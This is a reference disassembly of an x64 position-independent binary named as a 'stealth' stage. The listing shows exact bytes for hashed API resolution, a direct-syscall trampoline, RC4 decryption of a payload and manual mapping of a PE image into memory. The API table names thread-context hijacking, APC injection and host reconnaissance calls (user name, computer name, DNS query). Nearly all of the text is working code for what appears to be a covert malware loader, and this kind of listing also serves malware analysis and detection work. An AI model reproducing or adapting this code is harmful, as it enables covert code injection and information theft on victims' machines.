; reference disassembly of 37_stage_core_stealth_wait_x64.bin (x64, 16000 bytes)
;==============================================================================
; entry point: 0x00000000
; API resolver: 0xfc0; module lookup: 0x1180; name hash: 0x1cf0
; wait logic: hash load 0x26b5, call 0x292b: WaitForSingleObject((HANDLE)-1, INFINITE) [rcx=-1, edx=-1] (blocking wait variant)
; code range: 0x0000..0x3e60; trailing data: 0x3e60..0x3e80 (32 bytes)
; sha256: 3d990d5212cf43544d71185f9ba84406d1cabd9ad37503ceccd13fa8b4d3a7d9
; API hashes observed in this module:
;   0x7d7f8ad8  RtlInitializeResource
;   0xd91c3f58  NtCreateThreadEx
;   0x5b702c37  NtAlertResumeThread
;   0xede63211  QueueUserAPC
;   0xc80d1dce  NtQueueApcThread
;   0x5056e39f  NtGetContextThread
;   0xd3f495eb  NtSetContextThread
;   0x5bf85008  GetThreadContext
;   0x628ee626  SetThreadContext
;   0x26d8a9e4  GetSystemTimeAsFileTime
;   0x2be62485  LoadLibraryExA
;   0x5775ba57  RtlLookupFunctionEntry
;   0xd811ed97  RtlAllocateHeap
;   0x97ad5c6a  BaseThreadInitThunk
;   0xbc61eedd  NtQueryInformationThread
;   0x4403dbad  RtlUserThreadStart
;   0xce1f3910  NtProtectVirtualMemory
;   0x6e2a0952  NtFlushInstructionCache
;   0x7cd38ecb  RtlFreeHeap
;   0x451b6c4c  LdrGetDllHandleEx
;   0x12e6f825  LdrGetProcedureAddress
;   0x45fdbaf4  RtlExitUserThread
;   0xfe6e3d5a  [module] kernel32.dll
;   0xcff37e2f  [module] kernelbase.dll
;   0x7bd7a4ab  WaitForSingleObject
;   0x0007c671  CreateThread
;   0xc5185ab8  unresolved API hash (used with export resolver)
;   0x1eb88720  GetEnvironmentStringsA
;   0x218882e6  FreeEnvironmentStringsA
;   0xe1d4e82b  GetComputerNameExA
;   0x81b69007  GetUserNameA
;   0xf9ca48e2  DnsQuery_A
;   0x1d49c73a  DnsFree
;   0x5470cdbf  WSAStartup
;   0x2d595d7c  WSACleanup
;   0x33aefb42  gethostbyname
;   0xc8fb9a2c  inet_ntoa
;   0xdf411511  NtAllocateVirtualMemory
;   0x7718dab0  NtOpenFile
;   0xedc557cd  NtReadFile
;   0x56c944ae  [module] ntdll.dll
;==============================================================================
; --- entry point (position independent) ---
00000000: 51                         push rcx
00000001: 52                         push rdx
00000002: 41 50                      push r8
00000004: 41 51                      push r9
00000006: 4c 89 c1                   mov rcx, r8
00000009: 4c 89 ca                   mov rdx, r9
0000000c: 48 83 ec 10                sub rsp, 0x10
00000010: e8 3b 1d 00 00             call 0x1d50
00000015: 48 83 c4 10                add rsp, 0x10
00000019: 41 59                      pop r9
0000001b: 41 58                      pop r8
0000001d: 5a                         pop rdx
0000001e: 59                         pop rcx
0000001f: 50                         push rax
00000020: 41 51                      push r9
00000022: 48 83 ec 10                sub rsp, 0x10
00000026: e8 25 1d 00 00             call 0x1d50
0000002b: 48 83 c4 10                add rsp, 0x10
0000002f: 48 89 c1                   mov rcx, rax
00000032: 41 59                      pop r9
00000034: 41 58                      pop r8
00000036: 48 83 ec 20                sub rsp, 0x20
0000003a: e8 01 24 00 00             call 0x2440
0000003f: eb 33                      jmp 0x74
00000041: eb 1b                      jmp 0x5e
00000043: eb 23                      jmp 0x68
00000045: eb 2d                      jmp 0x74
00000047: eb 37                      jmp 0x80
00000049: eb 41                      jmp 0x8c
0000004b: eb 1b                      jmp 0x68
0000004d: eb 06                      jmp 0x55
0000004f: eb 04                      jmp 0x55
00000051: eb 02                      jmp 0x55
00000053: eb 13                      jmp 0x68
00000055: 49 89 ca                   mov r10, rcx
00000058: 4c 89 c0                   mov rax, r8
0000005b: 41 ff e1                   jmp r9
0000005e: 49 89 ca                   mov r10, rcx
00000061: 4c 89 c8                   mov rax, r9
00000064: ff 64 24 28                jmp qword ptr [rsp + 0x28]
00000068: 49 89 ca                   mov r10, rcx
0000006b: 48 8b 44 24 30             mov rax, qword ptr [rsp + 0x30]
00000070: ff 64 24 38                jmp qword ptr [rsp + 0x38]
00000074: 49 89 ca                   mov r10, rcx
00000077: 48 8b 44 24 38             mov rax, qword ptr [rsp + 0x38]
0000007c: ff 64 24 40                jmp qword ptr [rsp + 0x40]
00000080: 49 89 ca                   mov r10, rcx
00000083: 48 8b 44 24 50             mov rax, qword ptr [rsp + 0x50]
00000088: ff 64 24 58                jmp qword ptr [rsp + 0x58]
0000008c: 49 89 ca                   mov r10, rcx
0000008f: 48 8b 44 24 60             mov rax, qword ptr [rsp + 0x60]
00000094: ff 64 24 68                jmp qword ptr [rsp + 0x68]
00000098: 48 8b 04 24                mov rax, qword ptr [rsp]
0000009c: c3                         ret
0000009d: 0f 1f 00                   nop dword ptr [rax]   ; GAS-encoding override (exact bytes)
000000a0: 48 2b 62 20                sub rsp, qword ptr [rdx + 0x20]
000000a4: 49 89 e0                   mov r8, rsp
000000a7: 4c 8b 4a 18                mov r9, qword ptr [rdx + 0x18]
000000ab: 4c 8b 52 20                mov r10, qword ptr [rdx + 0x20]
000000af: 4d 31 db                   xor r11, r11
000000b2: e9 07 01 00 00             jmp 0x1be
000000b7: 4c 8b 11                   mov r10, qword ptr [rcx]
000000ba: 48 8b 41 08                mov rax, qword ptr [rcx + 8]
000000be: 48 c1 e0 03                shl rax, 3
000000c2: e9 0d 01 00 00             jmp 0x1d4
000000c7: 49 8b 45 10                mov rax, qword ptr [r13 + 0x10]
000000cb: 48 85 c0                   test rax, rax
000000ce: 74 18                      je 0xe8
000000d0: 48 83 f8 04                cmp rax, 4
000000d4: 74 5a                      je 0x130
000000d6: 48 83 f8 01                cmp rax, 1
000000da: 74 1e                      je 0xfa
000000dc: 48 83 f8 03                cmp rax, 3
000000e0: 74 3c                      je 0x11e
000000e2: 48 83 f8 02                cmp rax, 2
000000e6: 74 24                      je 0x10c
000000e8: 49 89 5d 10                mov qword ptr [r13 + 0x10], rbx
000000ec: 48 8d 1d 00 00 00 00       lea rbx, [rip]
000000f3: 48 83 eb b1                sub rbx, -0x4f
000000f7: 41 ff e2                   jmp r10
000000fa: 49 89 6d 10                mov qword ptr [r13 + 0x10], rbp
000000fe: 48 8d 2d 00 00 00 00       lea rbp, [rip]
00000105: 48 83 ed c3                sub rbp, -0x3d
00000109: 41 ff e2                   jmp r10
0000010c: 49 89 7d 10                mov qword ptr [r13 + 0x10], rdi
00000110: 48 8d 3d 00 00 00 00       lea rdi, [rip]
00000117: 48 83 ef d5                sub rdi, -0x2b
0000011b: 41 ff e2                   jmp r10
0000011e: 49 89 75 10                mov qword ptr [r13 + 0x10], rsi
00000122: 48 8d 35 00 00 00 00       lea rsi, [rip]
00000129: 48 83 ee e7                sub rsi, -0x19
0000012d: 41 ff e2                   jmp r10
00000130: 4d 89 65 10                mov qword ptr [r13 + 0x10], r12
00000134: 4c 8d 25 00 00 00 00       lea r12, [rip]
0000013b: 49 83 ec f9                sub r12, -7
0000013f: 41 ff e2                   jmp r10
00000142: 49 8b 4d 08                mov rcx, qword ptr [r13 + 8]
00000146: 48 85 c9                   test rcx, rcx
00000149: 74 1f                      je 0x16a
0000014b: 48 83 f9 02                cmp rcx, 2
0000014f: 74 25                      je 0x176
00000151: 48 83 f9 04                cmp rcx, 4
00000155: 74 2b                      je 0x182
00000157: 48 83 f9 01                cmp rcx, 1
0000015b: 74 13                      je 0x170
0000015d: 48 83 f9 03                cmp rcx, 3
00000161: 74 19                      je 0x17c
00000163: 49 8b 65 00                mov rsp, qword ptr [r13]
00000167: 41 5d                      pop r13
00000169: c3                         ret
0000016a: 49 8b 5d 10                mov rbx, qword ptr [r13 + 0x10]
0000016e: eb f3                      jmp 0x163
00000170: 49 8b 6d 10                mov rbp, qword ptr [r13 + 0x10]
00000174: eb ed                      jmp 0x163
00000176: 49 8b 7d 10                mov rdi, qword ptr [r13 + 0x10]
0000017a: eb e7                      jmp 0x163
0000017c: 49 8b 75 10                mov rsi, qword ptr [r13 + 0x10]
00000180: eb e1                      jmp 0x163
00000182: 4d 8b 65 10                mov r12, qword ptr [r13 + 0x10]
00000186: eb db                      jmp 0x163
00000188: 41 55                      push r13
0000018a: 49 89 d5                   mov r13, rdx
0000018d: 48 89 22                   mov qword ptr [rdx], rsp
00000190: 48 81 ec 00 04 00 00       sub rsp, 0x400
00000197: 48 31 c0                   xor rax, rax
0000019a: 50                         push rax
0000019b: 48 8b 42 20                mov rax, qword ptr [rdx + 0x20]
0000019f: 48 83 c0 10                add rax, 0x10
000001a3: 48 83 e0 0f                and rax, 0xf
000001a7: 48 85 c0                   test rax, rax
000001aa: 0f 84 f0 fe ff ff          je 0xa0
000001b0: 48 83 e4 f0                and rsp, 0xfffffffffffffff0
000001b4: 58                         pop rax
000001b5: 48 31 c0                   xor rax, rax
000001b8: 50                         push rax
000001b9: e9 e2 fe ff ff             jmp 0xa0
000001be: 4d 39 d3                   cmp r11, r10
000001c1: 0f 8d f0 fe ff ff          jge 0xb7
000001c7: 43 8a 04 19                mov al, byte ptr [r9 + r11]
000001cb: 43 88 04 18                mov byte ptr [r8 + r11], al
000001cf: 49 ff c3                   inc r11
000001d2: eb ea                      jmp 0x1be
000001d4: 4c 8b 44 01 08             mov r8, qword ptr [rcx + rax + 8]
000001d9: 4c 89 04 04                mov qword ptr [rsp + rax], r8
000001dd: 48 83 e8 08                sub rax, 8
000001e1: 75 f1                      jne 0x1d4
000001e3: 48 8b 51 18                mov rdx, qword ptr [rcx + 0x18]
000001e7: 4c 8b 41 20                mov r8, qword ptr [rcx + 0x20]
000001eb: 4c 8b 49 28                mov r9, qword ptr [rcx + 0x28]
000001ef: 48 8b 49 10                mov rcx, qword ptr [rcx + 0x10]
000001f3: e9 cf fe ff ff             jmp 0xc7
000001f8: 0f 1f 84 00 00 00 00 00    nop dword ptr [rax + rax]   ; GAS-encoding override (exact bytes)
00000200: 55                         push rbp
00000201: 31 c0                      xor eax, eax
00000203: 48 89 e5                   mov rbp, rsp
00000206: 41 55                      push r13
00000208: 49 89 d5                   mov r13, rdx
0000020b: 41 54                      push r12
0000020d: 57                         push rdi
0000020e: 4c 89 cf                   mov rdi, r9
00000211: 56                         push rsi
00000212: 44 89 c6                   mov esi, r8d
00000215: 53                         push rbx
00000216: 48 89 cb                   mov rbx, rcx
00000219: 48 83 e4 f0                and rsp, 0xfffffffffffffff0
0000021d: 48 81 ec 20 01 00 00       sub rsp, 0x120
00000224: 44 8b 4d 30                mov r9d, dword ptr [rbp + 0x30]
00000228: 4c 8d 64 24 20             lea r12, [rsp + 0x20]
0000022d: 0f 1f 00                   nop dword ptr [rax]   ; GAS-encoding override (exact bytes)
00000230: 41 88 04 04                mov byte ptr [r12 + rax], al
00000234: 48 83 c0 01                add rax, 1
00000238: 48 3d 00 01 00 00          cmp rax, 0x100
0000023e: 75 f0                      jne 0x230
00000240: 4d 89 e3                   mov r11, r12
00000243: 45 31 c0                   xor r8d, r8d
00000246: 45 31 d2                   xor r10d, r10d
00000249: 0f 1f 80 00 00 00 00       nop dword ptr [rax]   ; GAS-encoding override (exact bytes)
00000250: 44 89 d0                   mov eax, r10d
00000253: 41 0f b6 0b                movzx ecx, byte ptr [r11]
00000257: 41 83 c2 01                add r10d, 1
0000025b: 49 83 c3 01                add r11, 1
0000025f: 99                         cdq
00000260: 41 f7 f9                   idiv r9d
00000263: 48 63 d2                   movsxd rdx, edx
00000266: 0f b6 04 17                movzx eax, byte ptr [rdi + rdx]
0000026a: 01 c8                      add eax, ecx
0000026c: 44 01 c0                   add eax, r8d
0000026f: 44 0f b6 c0                movzx r8d, al
00000273: 0f b6 c0                   movzx eax, al
00000276: 4c 01 e0                   add rax, r12
00000279: 0f b6 10                   movzx edx, byte ptr [rax]
0000027c: 41 88 53 ff                mov byte ptr [r11 - 1], dl
00000280: 88 08                      mov byte ptr [rax], cl
00000282: 41 81 fa 00 01 00 00       cmp r10d, 0x100
00000289: 75 c5                      jne 0x250
0000028b: 41 89 f1                   mov r9d, esi
0000028e: 49 89 d8                   mov r8, rbx
00000291: 4c 89 ea                   mov rdx, r13
00000294: 4c 89 e1                   mov rcx, r12
00000297: e8 14 00 00 00             call 0x2b0
0000029c: 48 8d 65 d8                lea rsp, [rbp - 0x28]
000002a0: 5b                         pop rbx
000002a1: 5e                         pop rsi
000002a2: 5f                         pop rdi
000002a3: 41 5c                      pop r12
000002a5: 41 5d                      pop r13
000002a7: 5d                         pop rbp
000002a8: c3                         ret
000002a9: 90                         nop
000002aa: 90                         nop
000002ab: 90                         nop
000002ac: 90                         nop
000002ad: 90                         nop
000002ae: 90                         nop
000002af: 90                         nop
000002b0: 45 85 c9                   test r9d, r9d
000002b3: 74 6b                      je 0x320
000002b5: 41 56                      push r14
000002b7: 45 31 db                   xor r11d, r11d
000002ba: 57                         push rdi
000002bb: 41 8d 79 ff                lea edi, [r9 - 1]
000002bf: 56                         push rsi
000002c0: 31 f6                      xor esi, esi
000002c2: 53                         push rbx
000002c3: 31 db                      xor ebx, ebx
000002c5: 0f 1f 00                   nop dword ptr [rax]   ; GAS-encoding override (exact bytes)
000002c8: 8d 46 01                   lea eax, [rsi + 1]
000002cb: 0f b6 f0                   movzx esi, al
000002ce: 0f b6 c0                   movzx eax, al
000002d1: 48 01 c8                   add rax, rcx
000002d4: 44 0f b6 08                movzx r9d, byte ptr [rax]
000002d8: 45 8d 14 19                lea r10d, [r9 + rbx]
000002dc: 41 0f b6 da                movzx ebx, r10b
000002e0: 45 0f b6 d2                movzx r10d, r10b
000002e4: 49 01 ca                   add r10, rcx
000002e7: 45 0f b6 32                movzx r14d, byte ptr [r10]
000002eb: 44 88 30                   mov byte ptr [rax], r14b
000002ee: 45 88 0a                   mov byte ptr [r10], r9b
000002f1: 44 02 08                   add r9b, byte ptr [rax]
000002f4: 45 0f b6 c9                movzx r9d, r9b
000002f8: 42 0f b6 04 09             movzx eax, byte ptr [rcx + r9]
000002fd: 43 32 04 18                xor al, byte ptr [r8 + r11]
00000301: 42 88 04 1a                mov byte ptr [rdx + r11], al
00000305: 4c 89 d8                   mov rax, r11
00000308: 49 83 c3 01                add r11, 1
0000030c: 48 39 f8                   cmp rax, rdi
0000030f: 75 b7                      jne 0x2c8
00000311: 5b                         pop rbx
00000312: 5e                         pop rsi
00000313: 5f                         pop rdi
00000314: 41 5e                      pop r14
00000316: c3                         ret
00000317: 66 0f 1f 84 00 00 00 00 00 nop word ptr [rax + rax]   ; GAS-encoding override (exact bytes)
00000320: c3                         ret
00000321: 90                         nop
00000322: 90                         nop
00000323: 90                         nop
00000324: 90                         nop
00000325: 90                         nop
00000326: 90                         nop
00000327: 90                         nop
00000328: 90                         nop
00000329: 90                         nop
0000032a: 90                         nop
0000032b: 90                         nop
0000032c: 90                         nop
0000032d: 90                         nop
0000032e: 90                         nop
0000032f: 90                         nop
00000330: 53                         push rbx
00000331: 45 31 c9                   xor r9d, r9d
00000334: 48 89 d3                   mov rbx, rdx
00000337: 45 31 db                   xor r11d, r11d
0000033a: 66 0f 1f 44 00 00          nop word ptr [rax + rax]   ; GAS-encoding override (exact bytes)
00000340: 44 89 c8                   mov eax, r9d
00000343: 46 0f b6 14 09             movzx r10d, byte ptr [rcx + r9]
00000348: 99                         cdq
00000349: 41 f7 f8                   idiv r8d
0000034c: 48 63 d2                   movsxd rdx, edx
0000034f: 0f b6 04 13                movzx eax, byte ptr [rbx + rdx]
00000353: 44 01 d0                   add eax, r10d
00000356: 44 01 d8                   add eax, r11d
00000359: 44 0f b6 d8                movzx r11d, al
0000035d: 0f b6 c0                   movzx eax, al
00000360: 48 01 c8                   add rax, rcx
00000363: 0f b6 10                   movzx edx, byte ptr [rax]
00000366: 42 88 14 09                mov byte ptr [rcx + r9], dl
0000036a: 49 83 c1 01                add r9, 1
0000036e: 44 88 10                   mov byte ptr [rax], r10b
00000371: 49 81 f9 00 01 00 00       cmp r9, 0x100
00000378: 75 c6                      jne 0x340
0000037a: 5b                         pop rbx
0000037b: c3                         ret
0000037c: 90                         nop
0000037d: 90                         nop
0000037e: 90                         nop
0000037f: 90                         nop
00000380: 48 63 42 3c                movsxd rax, dword ptr [rdx + 0x3c]
00000384: 41 89 c8                   mov r8d, ecx
00000387: 48 01 c2                   add rdx, rax
0000038a: 0f b7 42 14                movzx eax, word ptr [rdx + 0x14]
0000038e: 48 8d 44 02 18             lea rax, [rdx + rax + 0x18]
00000393: 39 48 14                   cmp dword ptr [rax + 0x14], ecx
00000396: 77 37                      ja 0x3cf
00000398: 0f b7 52 06                movzx edx, word ptr [rdx + 6]
0000039c: 66 85 d2                   test dx, dx
0000039f: 74 2b                      je 0x3cc
000003a1: 83 ea 01                   sub edx, 1
000003a4: 0f b7 d2                   movzx edx, dx
000003a7: 48 8d 14 92                lea rdx, [rdx + rdx*4]
000003ab: 4c 8d 44 d0 28             lea r8, [rax + rdx*8 + 0x28]
000003b0: 8b 50 0c                   mov edx, dword ptr [rax + 0xc]
000003b3: 39 ca                      cmp edx, ecx
000003b5: 77 0c                      ja 0x3c3
000003b7: 44 8b 48 10                mov r9d, dword ptr [rax + 0x10]
000003bb: 41 01 d1                   add r9d, edx
000003be: 41 39 c9                   cmp r9d, ecx
000003c1: 77 15                      ja 0x3d8
000003c3: 48 83 c0 28                add rax, 0x28
000003c7: 49 39 c0                   cmp r8, rax
000003ca: 75 e4                      jne 0x3b0
000003cc: 45 31 c0                   xor r8d, r8d
000003cf: 44 89 c0                   mov eax, r8d
000003d2: c3                         ret
000003d3: 0f 1f 44 00 00             nop dword ptr [rax + rax]   ; GAS-encoding override (exact bytes)
000003d8: 44 8b 40 14                mov r8d, dword ptr [rax + 0x14]
000003dc: 41 29 d0                   sub r8d, edx
000003df: 41 01 c8                   add r8d, ecx
000003e2: 44 89 c0                   mov eax, r8d
000003e5: c3                         ret
000003e6: 90                         nop
000003e7: 90                         nop
000003e8: 90                         nop
000003e9: 90                         nop
000003ea: 90                         nop
000003eb: 90                         nop
000003ec: 90                         nop
000003ed: 90                         nop
000003ee: 90                         nop
000003ef: 90                         nop
000003f0: 55                         push rbp
000003f1: 48 89 e5                   mov rbp, rsp
000003f4: 41 57                      push r15
000003f6: 41 56                      push r14
000003f8: 41 55                      push r13
000003fa: 41 54                      push r12
000003fc: 49 89 cc                   mov r12, rcx
000003ff: 57                         push rdi
00000400: 56                         push rsi
00000401: 48 89 d6                   mov rsi, rdx
00000404: ba 40 01 00 00             mov edx, 0x140
00000409: 53                         push rbx
0000040a: 48 83 e4 f0                and rsp, 0xfffffffffffffff0
0000040e: 48 81 ec 10 01 00 00       sub rsp, 0x110
00000415: 48 8b 99 f0 02 00 00       mov rbx, qword ptr [rcx + 0x2f0]
0000041c: 31 c9                      xor ecx, ecx
0000041e: 48 c7 44 24 78 00 00 00 00 mov qword ptr [rsp + 0x78], 0
00000427: 48 c7 84 24 80 00 00 00 00 00 00 00 mov qword ptr [rsp + 0x80], 0
00000433: 48 63 7b 3c                movsxd rdi, dword ptr [rbx + 0x3c]
00000437: 48 c7 84 24 88 00 00 00 00 00 00 00 mov qword ptr [rsp + 0x88], 0
00000443: 48 01 df                   add rdi, rbx
00000446: 8b 47 50                   mov eax, dword ptr [rdi + 0x50]
00000449: 48 89 84 24 90 00 00 00    mov qword ptr [rsp + 0x90], rax
00000451: e8 fa 18 00 00             call 0x1d50
00000456: 48 8d 4c 24 78             lea rcx, [rsp + 0x78]
0000045b: 4c 8d 8c 24 90 00 00 00    lea r9, [rsp + 0x90]
00000463: 49 89 c5                   mov r13, rax
00000466: 49 8b 84 24 d8 02 00 00    mov rax, qword ptr [r12 + 0x2d8]
0000046e: 4c 8d 84 24 88 00 00 00    lea r8, [rsp + 0x88]
00000476: 49 89 45 18                mov qword ptr [r13 + 0x18], rax
0000047a: 49 8b 04 24                mov rax, qword ptr [r12]
0000047e: 49 89 85 28 01 00 00       mov qword ptr [r13 + 0x128], rax
00000485: 49 8b 44 24 08             mov rax, qword ptr [r12 + 8]
0000048a: 49 89 85 30 01 00 00       mov qword ptr [r13 + 0x130], rax
00000491: 49 8b 44 24 10             mov rax, qword ptr [r12 + 0x10]
00000496: 49 89 85 38 01 00 00       mov qword ptr [r13 + 0x138], rax
0000049d: 48 8d 84 24 80 00 00 00    lea rax, [rsp + 0x80]
000004a5: 4c 89 6c 24 28             mov qword ptr [rsp + 0x28], r13
000004aa: 48 89 c2                   mov rdx, rax
000004ad: 4c 89 64 24 20             mov qword ptr [rsp + 0x20], r12
000004b2: 48 89 44 24 68             mov qword ptr [rsp + 0x68], rax
000004b7: e8 14 29 00 00             call 0x2dd0
000004bc: 48 8b 8c 24 80 00 00 00    mov rcx, qword ptr [rsp + 0x80]
000004c4: 44 8b 47 54                mov r8d, dword ptr [rdi + 0x54]
000004c8: 48 89 da                   mov rdx, rbx
000004cb: e8 d0 2a 00 00             call 0x2fa0
000004d0: 0f b7 47 14                movzx eax, word ptr [rdi + 0x14]
000004d4: 0f b7 4f 06                movzx ecx, word ptr [rdi + 6]
000004d8: 48 8d 44 07 18             lea rax, [rdi + rax + 0x18]
000004dd: 85 c9                      test ecx, ecx
000004df: 74 3d                      je 0x51e
000004e1: 8d 51 ff                   lea edx, [rcx - 1]
000004e4: 4c 8d 78 28                lea r15, [rax + 0x28]
000004e8: 48 8d 14 92                lea rdx, [rdx + rdx*4]
000004ec: 4d 8d 34 d7                lea r14, [r15 + rdx*8]
000004f0: eb 0a                      jmp 0x4fc
000004f2: 66 0f 1f 44 00 00          nop word ptr [rax + rax]   ; GAS-encoding override (exact bytes)
000004f8: 49 83 c7 28                add r15, 0x28
000004fc: 8b 50 14                   mov edx, dword ptr [rax + 0x14]
000004ff: 44 8b 40 10                mov r8d, dword ptr [rax + 0x10]
00000503: 8b 48 0c                   mov ecx, dword ptr [rax + 0xc]
00000506: 48 03 8c 24 80 00 00 00    add rcx, qword ptr [rsp + 0x80]
0000050e: 48 01 da                   add rdx, rbx
00000511: e8 8a 2a 00 00             call 0x2fa0
00000516: 4c 89 f8                   mov rax, r15
00000519: 4d 39 f7                   cmp r15, r14
0000051c: 75 da                      jne 0x4f8
0000051e: 48 8b 54 24 68             mov rdx, qword ptr [rsp + 0x68]
00000523: 48 89 f9                   mov rcx, rdi
00000526: e8 a5 12 00 00             call 0x17d0
0000052b: 48 8b 94 24 80 00 00 00    mov rdx, qword ptr [rsp + 0x80]
00000533: 44 8b 77 28                mov r14d, dword ptr [rdi + 0x28]
00000537: 49 8b 8c 24 00 03 00 00    mov rcx, qword ptr [r12 + 0x300]
0000053f: 49 8d 04 16                lea rax, [r14 + rdx]
00000543: 48 89 44 24 60             mov qword ptr [rsp + 0x60], rax
00000548: 48 63 42 3c                movsxd rax, dword ptr [rdx + 0x3c]
0000054c: 48 01 d0                   add rax, rdx
0000054f: 0f b7 50 14                movzx edx, word ptr [rax + 0x14]
00000553: 0f b7 58 06                movzx ebx, word ptr [rax + 6]
00000557: 4c 8d 54 10 18             lea r10, [rax + rdx + 0x18]
0000055c: 49 8b 84 24 e0 02 00 00    mov rax, qword ptr [r12 + 0x2e0]
00000564: ba 08 00 00 00             mov edx, 8
00000569: 4c 89 54 24 68             mov qword ptr [rsp + 0x68], r10
0000056e: 49 89 45 00                mov qword ptr [r13], rax
00000572: 49 8b 84 24 e8 02 00 00    mov rax, qword ptr [r12 + 0x2e8]
0000057a: 49 89 45 08                mov qword ptr [r13 + 8], rax
0000057e: e8 cd 17 00 00             call 0x1d50
00000583: 41 8b 94 24 18 02 00 00    mov edx, dword ptr [r12 + 0x218]
0000058b: 4c 8b 54 24 68             mov r10, qword ptr [rsp + 0x68]
00000590: 49 89 45 10                mov qword ptr [r13 + 0x10], rax
00000594: 49 8b 84 24 10 02 00 00    mov rax, qword ptr [r12 + 0x210]
0000059c: 8d 4a ff                   lea ecx, [rdx - 1]
0000059f: 41 89 95 80 00 00 00       mov dword ptr [r13 + 0x80], edx
000005a6: 49 89 45 78                mov qword ptr [r13 + 0x78], rax
000005aa: 31 c0                      xor eax, eax
000005ac: 85 d2                      test edx, edx
000005ae: 7e 1c                      jle 0x5cc
000005b0: 49 8b 94 c4 20 02 00 00    mov rdx, qword ptr [r12 + rax*8 + 0x220]
000005b8: 49 89 94 c5 88 00 00 00    mov qword ptr [r13 + rax*8 + 0x88], rdx
000005c0: 48 89 c2                   mov rdx, rax
000005c3: 48 83 c0 01                add rax, 1
000005c7: 48 39 d1                   cmp rcx, rdx
000005ca: 75 e4                      jne 0x5b0
000005cc: 48 8b 84 24 90 00 00 00    mov rax, qword ptr [rsp + 0x90]
000005d4: 48 8b 94 24 80 00 00 00    mov rdx, qword ptr [rsp + 0x80]
000005dc: 4d 89 55 30                mov qword ptr [r13 + 0x30], r10
000005e0: 41 89 5d 38                mov dword ptr [r13 + 0x38], ebx
000005e4: 49 89 45 28                mov qword ptr [r13 + 0x28], rax
000005e8: 65 48 8b 04 25 60 00 00 00 mov rax, qword ptr gs:[0x60]
000005f1: 48 8b 80 bc 00 00 00       mov rax, qword ptr [rax + 0xbc]
000005f8: 49 89 55 20                mov qword ptr [r13 + 0x20], rdx
000005fc: 83 e0 70                   and eax, 0x70
000005ff: 3c 70                      cmp al, 0x70
00000601: 0f 84 ca 03 00 00          je 0x9d1
00000607: 8d 43 ff                   lea eax, [rbx - 1]
0000060a: 85 db                      test ebx, ebx
0000060c: 0f 84 be 00 00 00          je 0x6d0
00000612: 49 8d 5a 28                lea rbx, [r10 + 0x28]
00000616: 48 8d 04 80                lea rax, [rax + rax*4]
0000061a: 48 8d 04 c3                lea rax, [rbx + rax*8]
0000061e: 4c 8d bc 24 a0 00 00 00    lea r15, [rsp + 0xa0]
00000626: 48 89 44 24 68             mov qword ptr [rsp + 0x68], rax
0000062b: 4c 8d b4 24 98 00 00 00    lea r14, [rsp + 0x98]
00000633: 48 8d 7c 24 74             lea rdi, [rsp + 0x74]
00000638: eb 3e                      jmp 0x678
0000063a: 66 0f 1f 44 00 00          nop word ptr [rax + rax]   ; GAS-encoding override (exact bytes)
00000640: 8b 44 24 74                mov eax, dword ptr [rsp + 0x74]
00000644: 48 89 7c 24 28             mov qword ptr [rsp + 0x28], rdi
00000649: 4d 89 f9                   mov r9, r15
0000064c: 4d 89 f0                   mov r8, r14
0000064f: 4c 89 e1                   mov rcx, r12
00000652: 89 44 24 20                mov dword ptr [rsp + 0x20], eax
00000656: 48 c7 c2 ff ff ff ff       mov rdx, 0xffffffffffffffff
0000065d: e8 ae 33 00 00             call 0x3a10
00000662: 49 89 da                   mov r10, rbx
00000665: 48 3b 5c 24 68             cmp rbx, qword ptr [rsp + 0x68]
0000066a: 74 64                      je 0x6d0
0000066c: 48 8b 94 24 80 00 00 00    mov rdx, qword ptr [rsp + 0x80]
00000674: 48 83 c3 28                add rbx, 0x28
00000678: 41 8b 42 0c                mov eax, dword ptr [r10 + 0xc]
0000067c: c7 44 24 74 00 00 00 00    mov dword ptr [rsp + 0x74], 0
00000684: 48 01 d0                   add rax, rdx
00000687: 48 89 84 24 98 00 00 00    mov qword ptr [rsp + 0x98], rax
0000068f: 41 8b 42 08                mov eax, dword ptr [r10 + 8]
00000693: 48 89 84 24 a0 00 00 00    mov qword ptr [rsp + 0xa0], rax
0000069b: 41 8b 42 24                mov eax, dword ptr [r10 + 0x24]
0000069f: a9 00 00 00 40             test eax, 0x40000000
000006a4: 74 0b                      je 0x6b1
000006a6: 99                         cdq
000006a7: 83 e2 02                   and edx, 2
000006aa: 83 c2 02                   add edx, 2
000006ad: 89 54 24 74                mov dword ptr [rsp + 0x74], edx
000006b1: 25 00 00 00 60             and eax, 0x60000000
000006b6: 3d 00 00 00 60             cmp eax, 0x60000000
000006bb: 75 83                      jne 0x640
000006bd: c7 44 24 74 20 00 00 00    mov dword ptr [rsp + 0x74], 0x20
000006c5: b8 20 00 00 00             mov eax, 0x20
000006ca: e9 75 ff ff ff             jmp 0x644
000006cf: 90                         nop
000006d0: 65 48 8b 04 25 30 00 00 00 mov rax, qword ptr gs:[0x30]
000006d9: 48 8b 40 60                mov rax, qword ptr [rax + 0x60]
000006dd: 4d 8b 84 24 f0 02 00 00    mov r8, qword ptr [r12 + 0x2f0]
000006e5: 31 d2                      xor edx, edx
000006e7: 48 8b 48 30                mov rcx, qword ptr [rax + 0x30]
000006eb: 41 ff 94 24 c8 00 00 00    call qword ptr [r12 + 0xc8]
000006f3: 45 0f b7 8c 24 80 01 00 00 movzx r9d, word ptr [r12 + 0x180]
000006fc: 66 45 85 c9                test r9w, r9w
00000700: 0f 85 f2 02 00 00          jne 0x9f8
00000706: 45 31 c0                   xor r8d, r8d
00000709: 31 d2                      xor edx, edx
0000070b: 48 c7 c1 ff ff ff ff       mov rcx, 0xffffffffffffffff
00000712: 41 ff 94 24 78 01 00 00    call qword ptr [r12 + 0x178]
0000071a: 49 8b 45 48                mov rax, qword ptr [r13 + 0x48]
0000071e: 48 85 c0                   test rax, rax
00000721: 0f 84 28 01 00 00          je 0x84f
00000727: 49 83 bc 24 b8 00 00 00 00 cmp qword ptr [r12 + 0xb8], 0
00000730: 0f 84 19 01 00 00          je 0x84f
00000736: 4d 8b 7d 60                mov r15, qword ptr [r13 + 0x60]
0000073a: 48 63 50 3c                movsxd rdx, dword ptr [rax + 0x3c]
0000073e: 31 c9                      xor ecx, ecx
00000740: 49 c1 ef 04                shr r15, 4
00000744: 8b 5c 10 50                mov ebx, dword ptr [rax + rdx + 0x50]
00000748: 44 89 fa                   mov edx, r15d
0000074b: c1 e2 04                   shl edx, 4
0000074e: 81 c3 ff 0f 00 00          add ebx, 0xfff
00000754: e8 f7 15 00 00             call 0x1d50
00000759: 81 e3 00 f0 ff ff          and ebx, 0xfffff000
0000075f: 48 89 c7                   mov rdi, rax
